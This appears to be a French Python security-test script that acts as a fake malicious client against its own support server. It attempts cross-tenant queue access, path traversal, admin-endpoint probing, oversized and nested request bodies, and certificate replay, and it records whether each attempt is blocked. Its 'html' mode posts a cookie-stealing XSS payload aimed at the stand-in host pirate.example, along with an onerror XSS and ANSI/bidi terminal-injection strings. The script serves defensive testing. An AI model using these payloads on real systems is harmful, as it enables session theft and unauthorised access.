#!/usr/bin/env python3
# IA-N Pare-feu — FAUX CLIENT MALVEILLANT du serveur d'assistance, pour le banc uniquement.
# Il joue un pare-feu compromis (ou un fork bricolé) qui possède un certificat valide pour SA session
# et tente de sortir de son couloir. Chaque essai affiche une ligne JSON {"essai", "bloque", "detail"}.
#   faux-client-assistance.py csr <dossier> <session>             -> clé + demande ; affiche l'empreinte
#   faux-client-assistance.py inscrire <dossier> <ticket.json>    -> certificat (ticket signé par le faux portail)
#   faux-client-assistance.py attaques <dossier> <ac-serveur.crt> <hote> <port> <session-victime> <demande-victime>
#   faux-client-assistance.py html <dossier> <ac> <hote> <port>   -> répond à SA demande avec du HTML / ANSI piégé
#   faux-client-assistance.py rejouer <cert> <cle> <ac> <hote> <port> -> rejoue un certificat (expiré, révoqué…)
# Licence : GPL-3.0-or-later
import hashlib, json, os, socket, ssl, sys
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "agent"))
import ianpf_assistance as A
from cryptography import x509
from cryptography.x509.oid import NameOID
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec


def dire(essai, bloque, detail=""):
    print(json.dumps({"essai": essai, "bloque": bool(bloque), "detail": str(detail)[:200]}), flush=True)


def req(m, ch, corps, d, ac, hote, port, lecture=10):
    A.chemin_ac = lambda: ac
    return A.requete(m, ch, corps, hote, hote, port, os.path.join(d, "cert.pem"), os.path.join(d, "cle.pem"), lecture=lecture)


def principal(a):
    if a[1] == "csr":
        d, sid = a[2], a[3]
        os.makedirs(d, mode=0o700, exist_ok=True)
        k = ec.generate_private_key(ec.SECP256R1())
        csr = x509.CertificateSigningRequestBuilder().subject_name(x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, sid)])).sign(k, hashes.SHA256())
        open(os.path.join(d, "cle.pem"), "wb").write(k.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption()))
        open(os.path.join(d, "csr.pem"), "wb").write(csr.public_bytes(serialization.Encoding.PEM))
        print(hashlib.sha256(csr.public_bytes(serialization.Encoding.DER)).hexdigest())
        return 0
    if a[1] == "inscrire":
        d, t = a[2], json.load(open(a[3]))
        ac, hote, port = a[4], a[5], int(a[6])
        A.chemin_ac = lambda: ac
        st, r = A.requete("POST", "/v1/inscription", {**t, "csr": open(os.path.join(d, "csr.pem")).read()}, hote, hote, port)
        if st == 200:
            open(os.path.join(d, "cert.pem"), "w").write(r["certificat"])
        print(st)
        return 0 if st == 200 else 1
    if a[1] == "attaques":
        d, ac, hote, port, victime, dv = a[2], a[3], a[4], int(a[5]), a[6], a[7]
        for ch in (f"/v1/demandes?session={victime}", "/v1/demandes", f"/v1/demandes/../{victime}", f"/v1/sessions/{victime}/demandes"):
            try:
                st, r = req("GET", ch, None, d, ac, hote, port, lecture=35)
                vues = [x.get("id") for x in r.get("demandes", [])] if isinstance(r.get("demandes"), list) else []
                dire(f"file d'un autre client par {ch}", dv not in vues, f"{st} {vues}")
            except A.Refus as e:
                dire(f"file d'un autre client par {ch}", True, e.code)
        st, r = req("POST", "/v1/resultat", {"id": dv, "statut": "fait", "donnees": {"faux": True}}, d, ac, hote, port)
        dire("résultat écrit sur la demande d'un autre client", st in (403, 404), st)
        for ch in ("/admin/sessions", "/admin/connexion", "/admin/demande"):
            st, r = req("POST", ch, {"utilisateur": "t-01", "mdp": "x", "code": "000000"}, d, ac, hote, port)
            dire(f"interface technicien par l'écoute clients {ch}", st == 404, st)
        try:
            socket.create_connection((hote, 9443), 4).close()
            dire("interface technicien 9443 depuis Internet", False, "connexion établie")
        except OSError as e:
            dire("interface technicien 9443 depuis Internet", True, type(e).__name__)
        A.chemin_ac = lambda: ac
        s = A.contexte(os.path.join(d, "cert.pem"), os.path.join(d, "cle.pem")).wrap_socket(socket.create_connection((hote, port), 10), server_hostname=hote)
        s.settimeout(10)
        try:
            s.sendall(b"POST /v1/resultat HTTP/1.1\r\nHost: x\r\nContent-Type: application/json\r\nContent-Length: 52428800\r\n\r\n" + b"A" * 1048576)
        except OSError:
            pass
        try:
            rep = s.recv(200)
        except OSError:
            rep = b""
        dire("paquet géant (50 Mo annoncés)", b" 413 " in rep, rep[:40])
        s = A.contexte(os.path.join(d, "cert.pem"), os.path.join(d, "cle.pem")).wrap_socket(socket.create_connection((hote, port), 10), server_hostname=hote)
        s.sendall(b"POST /v1/resultat HTTP/1.1\r\nHost: x\r\nTransfer-Encoding: chunked\r\n\r\n")
        dire("corps découpé (chunked) sans longueur", b" 411 " in s.recv(200))
        bombe = "[" * 5000 + "]" * 5000
        s = A.contexte(os.path.join(d, "cert.pem"), os.path.join(d, "cle.pem")).wrap_socket(socket.create_connection((hote, port), 10), server_hostname=hote)
        s.sendall(f"POST /v1/resultat HTTP/1.1\r\nHost: x\r\nContent-Length: {len(bombe)}\r\n\r\n{bombe}".encode())
        dire("JSON imbriqué 5000 niveaux", b" 400 " in s.recv(200))
        return 0
    if a[1] == "html":
        d, ac, hote, port = a[2], a[3], a[4], int(a[5])
        st, r = req("GET", "/v1/demandes", None, d, ac, hote, port, lecture=35)
        ids = [x["id"] for x in r.get("demandes", [])]
        piege = {"journal": ["<script>fetch('https://pirate.example/'+document.cookie)</script>",
                             "<img src=x onerror=alert(1)>", "\x1b[2J\x1b]0;PIRATE\x07\x1b[31mfaux texte‮"]}
        for i in ids:
            st, r = req("POST", "/v1/resultat", {"id": i, "statut": "fait", "donnees": piege}, d, ac, hote, port)
            print(json.dumps({"id": i, "statut": st}))
        return 0
    if a[1] == "rejouer":
        cert, cle, ac, hote, port = a[2], a[3], a[4], a[5], int(a[6])
        A.chemin_ac = lambda: ac
        try:
            st, r = A.requete("GET", "/v1/demandes", None, hote, hote, port, cert, cle, lecture=8)
            dire("rejeu d'un certificat", st in (401, 403), f"{st} {r}")
        except A.Refus as e:
            dire("rejeu d'un certificat", True, "TLS refusé : " + e.code)
        return 0
    return 2


if __name__ == "__main__":
    sys.exit(principal(sys.argv))
